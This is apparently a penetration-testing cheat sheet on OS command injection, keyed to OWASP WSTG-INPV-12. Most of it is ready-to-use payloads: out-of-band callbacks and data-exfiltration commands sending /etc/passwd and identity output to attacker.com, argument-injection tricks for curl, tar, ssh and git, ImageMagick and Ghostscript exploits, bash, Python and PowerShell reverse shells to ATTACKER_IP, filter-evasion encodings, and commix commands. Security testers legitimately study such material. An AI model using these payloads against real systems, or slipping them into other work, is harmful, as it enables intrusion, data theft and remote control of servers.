# OS Command Injection

> **OWASP Mapping:** WSTG-INPV-12 — Testing for Command Injection
> **OWASP Top 10:** A03:2021 — Injection
> **CWE:** CWE-78
> **Detection Risk:** High
> **Impact Risk:** Critical

---

## Strategic Overview

Command injection occurs when an application passes user-supplied input to a system shell command without proper sanitization. This vulnerability provides direct operating system access, making it one of the most severe findings in web application assessments.

The attack differs from code injection (which executes within the application runtime) in that it targets the underlying OS shell. Common vulnerable patterns include applications that call system utilities for file processing, network operations, PDF generation, image manipulation, email handling, and system administration functions.

Command injection vs argument injection is an important distinction. Command injection introduces entirely new commands using shell metacharacters, while argument injection manipulates the flags and arguments of the intended command without breaking out of it.

## Technical Deep-Dive

### Shell Metacharacters for Command Chaining

These characters allow appending additional commands:

| Metacharacter | Behavior | Example |
|--------------|----------|---------|
| `;` | Sequential execution (Linux) | `input; whoami` |
| `\|` | Pipe output to next command | `input \| whoami` |
| `\|\|` | Execute if first fails | `input \|\| whoami` |
| `&&` | Execute if first succeeds | `input && whoami` |
| `` `command` `` | Command substitution (backticks) | `` input`whoami` `` |
| `$(command)` | Command substitution | `input$(whoami)` |
| `\n` or `%0a` | Newline — new command on many shells | `input%0awhoami` |
| `\r\n` or `%0d%0a` | CRLF — same as newline | `input%0d%0awhoami` |
| `>` | Redirect output to file | `input > /tmp/out` |
| `<` | Read input from file | `input < /etc/passwd` |

#### Basic Detection Payloads

```bash
# Linux
; id
| id
|| id
& id
&& id
`id`
$(id)
%0a id
;{id}

# Windows
& whoami
| whoami
|| whoami
&& whoami
%0a whoami
```

### Blind Command Injection Detection

When command output is not reflected in the response, use out-of-band or time-based techniques.

#### Time-Based Detection

```bash
# Linux — sleep
; sleep 10
| sleep 10
`sleep 10`
$(sleep 10)

# Linux — ping (controlled delay)
; ping -c 10 127.0.0.1
| ping -c 10 127.0.0.1

# Windows — ping
& ping -n 10 127.0.0.1
| ping -n 10 127.0.0.1

# Windows — timeout
& timeout /t 10
```

Monitor response time. A consistent delay matching the injected value confirms execution.

#### Out-of-Band Detection (OOB)

Use Burp Collaborator, interactsh, or a controlled DNS/HTTP server:

```bash
# DNS callback — Linux
; nslookup attacker.com
; dig attacker.com
; host attacker.com
$(nslookup attacker.com)
`nslookup attacker.com`

# DNS callback — Windows
& nslookup attacker.com
| nslookup attacker.com

# HTTP callback — Linux
; curl http://attacker.com/confirm
; wget http://attacker.com/confirm
$(curl http://attacker.com/confirm)

# HTTP callback — Windows
& certutil -urlcache -f http://attacker.com/confirm out.txt
& powershell -c "Invoke-WebRequest http://attacker.com/confirm"

# Data exfiltration via DNS
; nslookup $(whoami).attacker.com
; dig $(cat /etc/hostname).attacker.com
; curl http://attacker.com/$(id|base64)

# Data exfiltration via HTTP
; curl http://attacker.com/?d=$(cat /etc/passwd|base64)
; wget http://attacker.com/?d=$(id|base64)

# Windows data exfiltration
& powershell -c "$d=[Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes((whoami)));Invoke-WebRequest http://attacker.com/?d=$d"
```

#### File-Based Detection

Write output to a web-accessible location:

```bash
# Linux
; id > /var/www/html/output.txt
; cat /etc/passwd > /var/www/html/output.txt

# Windows
& whoami > C:\inetpub\wwwroot\output.txt
```

### Argument Injection

Manipulate the arguments of the intended command rather than injecting new commands. This bypasses filters that block shell metacharacters but not flag characters.

```bash
# Example: Application runs: curl USER_INPUT
# Inject flags:
--output /var/www/html/shell.php -d @/etc/passwd http://attacker.com/shell.php
-o /tmp/shell.php http://attacker.com/shell.php

# Example: Application runs: tar -cf archive.tar USER_INPUT
# Inject tar flags for command execution:
--checkpoint=1 --checkpoint-action=exec=id file.txt

# Example: Application runs: find /uploads -name USER_INPUT
# Inject find predicates:
-name test -exec id \;
. -exec /bin/sh -c 'id' \;

# Example: Application runs: ssh USER_INPUT
# Inject ProxyCommand:
-o ProxyCommand="curl attacker.com/?d=$(whoami)" user@host

# Example: Application runs: git clone USER_INPUT
# ext protocol abuse:
ext::sh -c curl%20http://attacker.com/?$(id)
```

### Context-Specific Injection

#### PDF Generators (wkhtmltopdf, Puppeteer, WeasyPrint)

```html
<!-- If user HTML is rendered to PDF -->
<iframe src="file:///etc/passwd" width="800" height="600"></iframe>
<script>document.location='http://attacker.com/?c='+document.cookie</script>
<link rel="stylesheet" href="http://attacker.com/callback">

<!-- wkhtmltopdf specific — header/footer injection -->
<meta http-equiv="refresh" content="0;url=file:///etc/passwd">

<!-- Server-side SSRF via PDF generation -->
<img src="http://169.254.169.254/latest/meta-data/iam/security-credentials/">
```

#### Image Processors (ImageMagick, GraphicsMagick)

```bash
# ImageMagick CVE-2016-3714 (ImageTragick) — still found in legacy apps
# Upload file with .svg, .mvg, or .png extension containing:

# SVG payload
<?xml version="1.0" standalone="no"?>
<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd">
<svg width="640" height="480" xmlns="http://www.w3.org/2000/svg">
<image width="640" height="480" href="https://attacker.com/callback" />
</svg>

# MSL payload (ImageMagick)
push graphic-context
viewbox 0 0 640 480
fill 'url(https://attacker.com/image.jpg"|id")'
pop graphic-context

# Ghostscript injection via EPS/PDF
%!PS
userdict /setpagedevice undef
legal
{ null restore } stopped { pop } if
(%pipe%id) (r) file dup dup
```

#### Email Functions (sendmail, mail())

```bash
# PHP mail() function — 5th parameter injection
# mail(to, subject, message, headers, additional_parameters)
# Inject into "additional_parameters":
-X/var/www/html/shell.php -OQueueDirectory=/tmp

# Header injection in recipient field
victim@example.com%0ACc:attacker@evil.com
victim@example.com%0ABcc:attacker@evil.com

# Sendmail/Postfix argument injection
-be ${run{/bin/sh -c 'id > /tmp/pwned'}}
```

#### FFmpeg / Media Processors

```bash
# SSRF via playlist
# Upload .m3u8 file:
#EXTM3U
#EXT-X-MEDIA-SEQUENCE:0
#EXTINF:10.0,
http://169.254.169.254/latest/meta-data/
#EXT-X-ENDLIST

# Local file read via concat protocol
# Upload .avi with crafted header pointing to file:///etc/passwd
```

### OS-Specific Payloads

#### Linux

```bash
# Reverse shell
; bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1'
; python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("ATTACKER_IP",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'
; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc ATTACKER_IP 4444 > /tmp/f

# File read without common utilities (when cat/more/less blocked)
; while read line; do echo $line; done < /etc/passwd
; paste /etc/passwd
; sort /etc/passwd
; rev /etc/passwd | rev
```

#### Windows

```powershell
# Reverse shell
& powershell -nop -c "$c=New-Object Net.Sockets.TCPClient('ATTACKER_IP',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length))-ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$s.Write(([Text.Encoding]::ASCII.GetBytes($r)),0,$r.Length)};$c.Close()"

# File read
& type C:\Windows\System32\drivers\etc\hosts
& powershell Get-Content C:\Users\Administrator\Desktop\flag.txt
```

### Restricted Character Bypass

```bash
# Without spaces (Linux)
;{id}
;id<>output
;cat</etc/passwd
;IFS=,;cmd=id;$cmd
${IFS}    # acts as space: cat${IFS}/etc/passwd
;X=$'cat\x20/etc/passwd';$X

# Without slashes
; cd ..; cd ..; cd etc; cat passwd

# Without specific characters — use hex/octal encoding
$(printf '\x69\x64')                    # executes "id"
$'\x63\x61\x74' $'\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64'  # cat /etc/passwd

# Using environment variables
;echo ${PATH:0:1}                       # extracts /
;${PATH:0:1}etc${PATH:0:1}passwd        # /etc/passwd

# Base64 bypass
;echo aWQ= | base64 -d | sh            # executes "id"
;bash -c '{echo,aWQ=}|{base64,-d}|{bash,-i}'

# Wildcard bypass
;cat /et?/pa??wd
;cat /etc/pas*

# Variable concatenation
;a=ca;b=t;c=/etc/passwd;$a$b $c
```

### Burp Suite Integration

- **Repeater:** Manually test each metacharacter against each parameter
- **Collaborator:** Generate unique Collaborator payloads for OOB detection in each parameter
  - Insert `$(nslookup COLLAB_DOMAIN)` and watch for DNS callbacks
- **Intruder:** Fuzz parameters with command injection payload lists
  - Use the "OS command injection" payload list from Burp's built-in wordlists
- **Scanner:** Active scan rules include command injection checks with time-delay and OOB techniques
- **Match and Replace:** Add headers or modify parameters consistently across all requests

### Tools

#### commix

```bash
# Basic usage
commix -u "http://target.com/page?ip=127.0.0.1"

# POST parameter
commix -u "http://target.com/page" --data="ip=127.0.0.1"

# From Burp request file
commix -r request.txt

# Specify OS and technique
commix -u "http://target.com/page?ip=127.0.0.1" --os=linux --technique=T
# Techniques: C=Classic, E=Eval-based, T=Time-based, F=File-based

# Get reverse shell
commix -u "http://target.com/page?ip=127.0.0.1" --os-cmd="id"
commix -u "http://target.com/page?ip=127.0.0.1" --reverse-tcp --lhost=ATTACKER_IP --lport=4444

# Through proxy
commix -u "http://target.com/page?ip=127.0.0.1" --proxy="http://127.0.0.1:8080"
```

## Detection & Mitigation Awareness

**Detection indicators:**
- WAF rules blocking shell metacharacters (`;`, `|`, `` ` ``, `$()`)
- System call monitoring (auditd on Linux, Sysmon on Windows) detecting unusual process chains
- Application logging capturing known command injection patterns
- Network monitoring detecting outbound connections from web server processes
- DNS query logging catching unusual subdomain lookups from web servers

**Evasion considerations:**
- Character encoding (URL, double URL, Unicode) to bypass input filters
- Newline characters (`%0a`) often bypass filters focused on `;` and `|`
- Argument injection bypasses metacharacter filters entirely
- Tab characters (`%09`) can replace spaces when space filtering is applied
- Out-of-band techniques avoid visible output that triggers response-based detection

## Cross-References

- [SSRF](../08-server-side-attacks/ssrf.md) — SSRF via command injection in server-side request functions
- [SSTI](ssti.md) — Template injection leading to code execution

## References

- OWASP Testing Guide: WSTG-INPV-12 - Testing for Command Injection
- PortSwigger Web Security Academy: OS Command Injection
- PayloadsAllTheThings: Command Injection
- commix documentation: https://github.com/commixproject/commix
- HackTricks: Command Injection
